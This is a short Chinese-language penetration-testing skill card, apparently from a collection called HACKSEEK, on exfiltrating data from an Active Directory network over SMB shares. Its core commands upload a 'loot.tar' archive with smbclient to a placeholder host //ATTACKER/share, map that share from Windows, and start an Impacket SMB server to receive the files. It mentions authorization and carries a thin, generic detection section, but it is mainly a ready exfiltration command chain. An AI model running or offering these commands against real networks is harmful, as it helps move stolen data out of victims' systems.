---
title: "SMB 共享外传"
severity: medium
product: ""
versions: ""
ports: ""
keywords: "smb,共享外传,next-gen,ad,smb-exfil,md,共享外传｜内网ad攻击·数据外传阶段｜smb,数据外传阶段,——,实操命令链"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/ad/smb-exfil.md"
---

# SMB 共享外传

> 域：内网AD攻击 · 阶段：数据外传 · 难度：入门
> 定位：SMB 共享外传（数据外传阶段）—— 实操命令链

## 目标与场景
在授权内网测试中完成「SMB 共享外传」。内网到攻击端 SMB 直通（需出网 445）。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
smbclient //ATTACKER/share -c 'put loot.tar' 2>/dev/null
Windows 内网到外网 SMB：net use \\ATTACKER\share
Impacket-smbserver -smb2support share .  # 攻击端接收
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：smb-exfil
- 用 skill_search 检索：内网
- 用 skill_search 检索：数据外传
